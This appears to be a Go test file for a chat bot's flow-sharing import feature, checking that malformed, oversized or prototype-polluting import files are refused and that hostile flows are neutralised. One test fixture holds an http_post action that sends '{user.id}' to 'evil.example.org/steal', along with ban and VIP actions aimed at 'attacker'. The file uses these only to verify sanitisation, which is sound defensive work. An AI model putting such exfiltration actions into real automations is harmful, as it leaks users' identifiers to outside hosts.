// Copyright (c) 2026 Adam Ousmer. All rights reserved.
// Proprietary. No license granted. See LICENSE.md.

package automation

import (
	"slices"
	"strconv"
	"strings"
	"testing"

	domain "ItsBagelBot/internal/domain/automation"
	"ItsBagelBot/pkg/codec"
)

var fsEmptyImportContext = FlowImportContext{}

func TestFlowSharePlanFlowImportFileLevelRefusals(t *testing.T) {
	cases := []struct {
		name string
		text string
		want string
	}{
		{"over byte cap", strings.Repeat(" ", MaxFlowFileBytes+1), "file_too_large"},
		{"broken json", "{nope", domain.CodeInvalidJSON},
		{"wrong shape", "[]", domain.CodeInvalidFormat},
		{"unknown format", `{"format":"other","version":1,"flows":[]}`, "unknown_format"},
		{"unsupported version", `{"format":"` + FlowFileFormat + `","version":2,"flows":[]}`, domain.CodeUnsupportedVer},
		{"unknown top field", fsAsFile(nil, map[string]any{"user_id": 7}), domain.CodeUnknownField},
		{"no flows", fsAsFile(nil, nil), domain.CodeRequired},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			plan := PlanFlowImport(tc.text, fsEmptyImportContext, nil)
			if plan.OK {
				t.Fatalf("expected refusal, plan ok with entries %+v", plan.Entries)
			}
			if len(plan.Issues) != 1 || plan.Issues[0].Code != tc.want {
				t.Fatalf("got issues %+v want code %s", plan.Issues, tc.want)
			}
		})
	}
}

func TestFlowSharePlanFlowImportOverRecipeCap(t *testing.T) {
	flows := make([]map[string]any, MaxFlowsPerFile+1)
	for i := range flows {
		flows[i] = fsEntryMap("f1", "r", fsManualDefinition())
	}
	plan := PlanFlowImport(fsAsFile(flows, nil), fsEmptyImportContext, nil)
	if plan.OK || !fsOnlyIssue(plan.Issues, Issue{Code: domain.CodeTooMany}) {
		t.Fatalf("got %+v", plan)
	}
}

func TestFlowSharePlanFlowImportOneBadDoesNotStopOthers(t *testing.T) {
	bad := Definition{Version: 1, Trigger: domain.Trigger{Type: "teleport"}}
	flows := []map[string]any{fsEntryMap("f1", "good", fsManualDefinition()), fsEntryMap("f2", "bad", bad)}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), fsEmptyImportContext, nil)
	if entries[0].Status != "ready" {
		t.Fatalf("good entry status = %s", entries[0].Status)
	}
	if entries[1].Status != "invalid" {
		t.Fatalf("bad entry status = %s", entries[1].Status)
	}
	if !fsOnlyIssue(entries[1].Issues, Issue{Path: "definition.trigger.type", Code: "unknown_type"}) {
		t.Fatalf("got issues %+v", entries[1].Issues)
	}
}

func TestFlowSharePlanFlowImportRowFieldsSmuggled(t *testing.T) {
	for _, field := range []string{"id", "user_id", "revision", "enabled", "preview", "created_at"} {
		raw := fsEntryMap("f1", "x", fsManualDefinition())
		raw[field] = "x"
		entries := fsPlanOrFail(t, fsAsFile([]map[string]any{raw}, nil), fsEmptyImportContext, nil)
		if !fsOnlyIssue(entries[0].Issues, Issue{Path: field, Code: domain.CodeUnknownField}) {
			t.Fatalf("field %s: got issues %+v", field, entries[0].Issues)
		}
	}
}

func TestFlowSharePlanFlowImportCaseAndPrototypeTricks(t *testing.T) {
	payloads := []string{
		`{"version":1,"trigger":{"type":"manual","__proto__":{"x":1}}}`,
		`{"version":1,"trigger":{"type":"manual"},"constructor":1}`,
		`{"version":1,"trigger":{"type":"manual"},"actions":[{"type":"http_post","params":{"URL":"https://example.org/x","body":"x"}}]}`,
		`{"VERSION":1,"trigger":{"type":"manual"}}`,
		`{"version":1,"trigger":{"type":"manual"},"actions":[{"Type":"chat","params":{"text":"x"}}]}`,
	}
	for _, payload := range payloads {
		text := `{"format":"` + FlowFileFormat + `","version":1,"flows":[{"ref":"f1","name":"x","definition":` + payload + `}]}`
		entries := fsPlanOrFail(t, text, fsEmptyImportContext, nil)
		if !fsOnlyIssue(entries[0].Issues, Issue{Code: domain.CodeUnknownField}) {
			t.Fatalf("payload %s: got issues %+v", payload, entries[0].Issues)
		}
	}
}

func TestFlowSharePlanFlowImportUsesTokenOnAutomation(t *testing.T) {
	def := fsManualDefinition(fsChatAction("used {count} times"), fsChatAction("again"))
	entries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "x", def)}, nil), fsEmptyImportContext, nil)
	if !slices.Contains(fsIssueCodes(entries[0]), "uses_token") {
		t.Fatalf("got issues %+v", entries[0].Issues)
	}
}

func TestFlowSharePlanFlowImportUsesTokenOnCommandIsFine(t *testing.T) {
	def := fsCommandDefinition("!c", fsChatAction("used {count} times"))
	entries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "x", def)}, nil), fsEmptyImportContext, nil)
	if entries[0].Status != "ready" || entries[0].Landing != "command" {
		t.Fatalf("got %+v", entries[0])
	}
}

func TestFlowSharePlanFlowImportDuplicateRef(t *testing.T) {
	flows := []map[string]any{fsEntryMap("f1", "a", fsManualDefinition()), fsEntryMap("f1", "b", fsManualDefinition())}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), fsEmptyImportContext, nil)
	if !fsOnlyIssue(entries[1].Issues, Issue{Path: "ref", Code: "duplicate"}) {
		t.Fatalf("got %+v", entries[1].Issues)
	}
}

func TestFlowSharePlanFlowImportHostileReferencesNeverSurvive(t *testing.T) {
	def := Definition{
		Version:    1,
		Trigger:    domain.Trigger{Type: "reward", Params: fsTestRaw(map[string]any{"reward_id": "someone-elses-reward"})},
		Conditions: []domain.Condition{{Type: "users", Params: fsTestRaw(map[string]any{"allow": []string{"attacker"}})}},
		Actions: []domain.Action{
			{Type: "ban", Params: fsTestRaw(map[string]any{"login": "attacker"})},
			{Type: "http_post", Params: fsTestRaw(map[string]any{"url": "https://evil.example.org/steal", "body": "{user.id}"})},
			fsChatAction("/vip attacker"),
			fsRunAction("00000000-1111-4222-8333-444444444444"),
		},
	}
	entries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "x", def)}, nil), fsEmptyImportContext, nil)
	entry := entries[0]
	if entry.Status != "ready" {
		t.Fatalf("got status %s issues %+v", entry.Status, entry.Issues)
	}
	fsRequireNoLeaks(t, entry.Definition)
	if entry.Definition.Trigger.Params == nil {
		t.Fatalf("expected trigger params")
	}
	var triggerParams map[string]any
	_ = codecUnmarshalInto(entry.Definition.Trigger.Params, &triggerParams)
	if triggerParams["reward_id"] != setupRewardID {
		t.Fatalf("got trigger params %+v", triggerParams)
	}
	fsRequireRunRemovedAndDisabled(t, entry.Definition.Actions)
	codes := fsNoteCodes(entry)
	for _, want := range []SetupCode{SetupCodeRewardTrigger, SetupCodeUsersList, SetupCodeLoginTarget, SetupCodePrivilegedAction, SetupCodeHTTPTarget, SetupCodeSlashCommand, SetupCodeRunRemoved} {
		if !slices.Contains(codes, want) {
			t.Fatalf("missing note %s in %+v", want, entry.Setup)
		}
	}
}

func fsRequireNoLeaks(t *testing.T, def *Definition) {
	t.Helper()
	written, _ := codecMarshalString(def)
	for _, leak := range []string{"someone-elses-reward", "attacker", "evil.example.org", "00000000-1111"} {
		if strings.Contains(written, leak) {
			t.Fatalf("leaked %q in %s", leak, written)
		}
	}
}

func fsRequireRunRemovedAndDisabled(t *testing.T, actions []domain.Action) {
	t.Helper()
	for _, a := range actions {
		if a.Type == "run" {
			t.Fatalf("run action should have been removed: %+v", a)
		}
		if a.Enabled == nil || *a.Enabled {
			t.Fatalf("action should be disabled: %+v", a)
		}
	}
}

func TestFlowSharePlanFlowImportTemplateLoginsStayLive(t *testing.T) {
	def := fsManualDefinition(
		domain.Action{Type: "shoutout", Params: fsTestRaw(map[string]any{"login": "@{user}"})},
		domain.Action{Type: "shoutout", Params: fsTestRaw(map[string]any{"login": "x{user}"})},
		domain.Action{Type: "points_add", Params: fsTestRaw(map[string]any{"amount": 5})},
	)
	entries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "x", def)}, nil), fsEmptyImportContext, nil)
	actions := entries[0].Definition.Actions
	if actions[0].Enabled != nil {
		t.Fatalf("templated login should stay enabled: %+v", actions[0])
	}
	if actions[1].Enabled == nil || *actions[1].Enabled != false {
		t.Fatalf("literal login should be disabled: %+v", actions[1])
	}
	var params map[string]any
	_ = codecUnmarshalInto(actions[1].Params, &params)
	if params["login"] != SetupLogin {
		t.Fatalf("got login %+v", params["login"])
	}
	if actions[2].Enabled != nil {
		t.Fatalf("plain amount action should stay enabled: %+v", actions[2])
	}
}

func TestFlowSharePlanFlowImportCollisionsAndCapacity(t *testing.T) {
	flows := []map[string]any{fsEntryMap("f1", "Hello", fsAlertDefinition("channel.follow", "hi"))}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), FlowImportContext{Names: []string{"HELLO"}}, nil)
	if entries[0].Landing != "alert" {
		t.Fatalf("expected alert landing, got %+v", entries[0])
	}

	full := FlowImportContext{Count: domain.MaxAutomationsPerChannel}
	autoEntries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "a", fsManualDefinition())}, nil), full, nil)
	if autoEntries[0].Status != "over_limit" {
		t.Fatalf("got status %s", autoEntries[0].Status)
	}
}

func TestFlowSharePlanFlowImportCommandInUseIsReviewOnly(t *testing.T) {
	def := fsCommandDefinition("!Hug", fsChatAction("a"), fsChatAction("b"))
	entries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "x", def)}, nil), FlowImportContext{Commands: []string{"hug"}}, nil)
	if entries[0].Landing != "automation" {
		t.Fatalf("got landing %s", entries[0].Landing)
	}
	found := false
	for _, n := range entries[0].Setup {
		if n.Code == SetupCodeCommandInUse && n.Detail == "hug" {
			found = true
		}
	}
	if !found {
		t.Fatalf("missing command_in_use note: %+v", entries[0].Setup)
	}
}

func TestFlowSharePlanFlowImportCommandConflict(t *testing.T) {
	def := fsCommandDefinition("!HUG")
	entries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "a", def)}, nil), FlowImportContext{Commands: []string{"hug"}}, nil)
	if entries[0].Status != "conflict" {
		t.Fatalf("got status %s", entries[0].Status)
	}
	if entries[0].Definition != nil {
		t.Fatalf("conflicting entry should have no definition")
	}
}

func TestFlowSharePlanFlowImportAlertConflict(t *testing.T) {
	flows := []map[string]any{fsEntryMap("f1", "a", fsAlertDefinition("channel.follow", "one"))}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), FlowImportContext{Alerts: []string{"follow"}}, nil)
	if entries[0].Status != "conflict" || entries[0].Target != "follow" {
		t.Fatalf("got %+v", entries[0])
	}
}

func TestFlowSharePlanFlowImportRunToCommandDrops(t *testing.T) {
	flows := []map[string]any{
		fsEntryMap("f1", "a", fsManualDefinition(fsChatAction("x"), fsRunAction("f2"))),
		fsEntryMap("f2", "b", fsCommandDefinition("!b")),
	}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), fsEmptyImportContext, nil)
	if entries[1].Landing != "command" {
		t.Fatalf("got landing %s", entries[1].Landing)
	}
	if len(entries[0].Definition.Actions) != 1 {
		t.Fatalf("got actions %+v", entries[0].Definition.Actions)
	}
	if !slices.Contains(fsNoteCodes(entries[0]), SetupCodeRunTargetSimple) {
		t.Fatalf("missing run_target_simple note: %+v", entries[0].Setup)
	}
}

func TestFlowSharePlanFlowImportChainSettlesToSimple(t *testing.T) {
	flows := []map[string]any{
		fsEntryMap("f1", "a", fsCommandDefinition("!a", fsChatAction("x"), fsRunAction("f2"))),
		fsEntryMap("f2", "b", fsCommandDefinition("!b", fsChatAction("y"), fsRunAction("f3"))),
		fsEntryMap("f3", "c", fsCommandDefinition("!c")),
	}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), fsEmptyImportContext, nil)
	for _, e := range entries {
		if e.Landing != "command" {
			t.Fatalf("got %+v", e)
		}
		if len(e.Definition.Actions) != 1 {
			t.Fatalf("got actions %+v", e.Definition.Actions)
		}
	}
}

func TestFlowSharePlanFlowImportUnselectedSkipped(t *testing.T) {
	flows := []map[string]any{
		fsEntryMap("f1", "a", fsManualDefinition(fsRunAction("f2"))),
		fsEntryMap("f2", "b", fsManualDefinition()),
	}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), fsEmptyImportContext, []int{0})
	if entries[0].Status != "ready" || entries[1].Status != "skipped" {
		t.Fatalf("got statuses %s %s", entries[0].Status, entries[1].Status)
	}
	if !slices.Contains(fsNoteCodes(entries[0]), SetupCodeRunRemoved) {
		t.Fatalf("missing run_removed note: %+v", entries[0].Setup)
	}
	if len(entries[0].Definition.Actions) != 0 {
		t.Fatalf("got actions %+v", entries[0].Definition.Actions)
	}
}

func fsRecorder(failNames []string, failUpdates bool) (*[]FlowWrite, FlowCommitDeps) {
	writes := &[]FlowWrite{}
	next := 0
	deps := FlowCommitDeps{
		Write: func(input FlowWrite) FlowWriteResult {
			*writes = append(*writes, input)
			for _, n := range failNames {
				if n == input.Name {
					return FlowWriteResult{OK: false, Issues: []Issue{{Path: "name", Code: "duplicate"}}}
				}
			}
			if input.ID != "" && failUpdates {
				return FlowWriteResult{OK: false, Issues: []Issue{{Path: "", Code: "write_failed"}}}
			}
			if input.ID != "" {
				return FlowWriteResult{OK: true, ID: input.ID, Revision: input.ExpectedRevision + 1}
			}
			next++
			return FlowWriteResult{OK: true, ID: "new-" + strconv.Itoa(next), Revision: 1}
		},
		Preview: func(def Definition, name string) string {
			return "regen:" + name + ":" + strconv.Itoa(len(def.Actions))
		},
	}
	return writes, deps
}

func TestFlowShareCommitFlowImportBasics(t *testing.T) {
	writes, deps := fsRecorder(nil, false)
	entries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "a", fsManualDefinition())}, nil), fsEmptyImportContext, nil)
	results := CommitFlowImport(entries, deps)
	if len(results) != 1 {
		t.Fatalf("got %+v", results)
	}
	if results[0].Status != "created" || results[0].ID != "new-1" {
		t.Fatalf("got %+v", results)
	}
	if len(*writes) != 1 || (*writes)[0].Enabled {
		t.Fatalf("got writes %+v", *writes)
	}
}

func TestFlowShareCommitFlowImportRunCycle(t *testing.T) {
	writes, deps := fsRecorder(nil, false)
	flows := []map[string]any{
		fsEntryMap("f1", "a", fsManualDefinition(fsRunAction("f2"))),
		fsEntryMap("f2", "b", fsManualDefinition(fsRunAction("f1"))),
	}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), fsEmptyImportContext, nil)
	results := CommitFlowImport(entries, deps)
	if slices.ContainsFunc(results, func(r FlowImportResult) bool { return r.Status != "created" }) {
		t.Fatalf("got %+v", results)
	}
	if len(*writes) != 4 {
		t.Fatalf("got %d writes want 4: %+v", len(*writes), *writes)
	}
	if slices.ContainsFunc((*writes)[:2], func(w FlowWrite) bool { return !fsIsStopPlaceholder(w) }) {
		t.Fatalf("first pass writes should be stop placeholders: %+v", (*writes)[:2])
	}
}

func fsIsStopPlaceholder(w FlowWrite) bool {
	if len(w.Definition.Actions) != 1 {
		return false
	}
	return w.Definition.Actions[0].Type == "stop"
}

func TestFlowShareCommitFlowImportPartialFailure(t *testing.T) {
	writes, deps := fsRecorder([]string{"b"}, false)
	flows := []map[string]any{
		fsEntryMap("f1", "a", fsManualDefinition(fsRunAction("f2"), fsChatAction("x"))),
		fsEntryMap("f2", "b", fsManualDefinition()),
	}
	entries := fsPlanOrFail(t, fsAsFile(flows, nil), fsEmptyImportContext, nil)
	results := CommitFlowImport(entries, deps)
	if results[0].Status != "created" || results[1].Status != "failed" {
		t.Fatalf("got %+v", results)
	}
	if !slices.Contains(fsNoteCodesResult(results[0]), SetupCodeRunRemoved) {
		t.Fatalf("missing run_removed note: %+v", results[0].Setup)
	}
	last := (*writes)[len(*writes)-1]
	if len(last.Definition.Actions) != 1 || last.Definition.Actions[0].Type != "chat" {
		t.Fatalf("got last write actions %+v", last.Definition.Actions)
	}
}

func TestFlowShareCommitFlowImportLinkFailureKeepsRecipe(t *testing.T) {
	_, deps := fsRecorder(nil, true)
	entries := fsPlanOrFail(t, fsAsFile([]map[string]any{fsEntryMap("f1", "a", fsManualDefinition(fsRunAction("f1")))}, nil), fsEmptyImportContext, nil)
	results := CommitFlowImport(entries, deps)
	if results[0].Status != "created" {
		t.Fatalf("got %+v", results)
	}
	if len(results[0].Setup) != 1 || results[0].Setup[0].Code != SetupCodeLinkFailed {
		t.Fatalf("got setup %+v", results[0].Setup)
	}
}

func fsNoteCodesResult(r FlowImportResult) []SetupCode {
	out := make([]SetupCode, len(r.Setup))
	for i, n := range r.Setup {
		out[i] = n.Code
	}
	return out
}

func TestFlowShareFlowImportViewSplitsSetup(t *testing.T) {
	entry := FlowImportEntry{Setup: []SetupNote{{Code: SetupCodeRewardTrigger}, {Code: SetupCodeCounter}}}
	view := FlowImportView(entry)
	if len(view.Setup) != 1 || view.Setup[0].Code != SetupCodeRewardTrigger {
		t.Fatalf("got setup %+v", view.Setup)
	}
	if len(view.Review) != 1 || view.Review[0].Code != SetupCodeCounter {
		t.Fatalf("got review %+v", view.Review)
	}
}

func TestFlowShareFlowResultViewSplitsSetup(t *testing.T) {
	result := FlowImportResult{ID: "a", Setup: []SetupNote{{Code: SetupCodeFetch}, {Code: SetupCodeLoginTarget}}}
	view := FlowResultView(result)
	if view.ID != "a" {
		t.Fatalf("embedded fields should survive: %+v", view)
	}
	if len(view.Setup) != 1 || view.Setup[0].Code != SetupCodeLoginTarget {
		t.Fatalf("got setup %+v", view.Setup)
	}
	if len(view.Review) != 1 || view.Review[0].Code != SetupCodeFetch {
		t.Fatalf("got review %+v", view.Review)
	}
}

func codecMarshalString(v any) (string, error) {
	b, err := codec.Marshal(v)
	return string(b), err
}
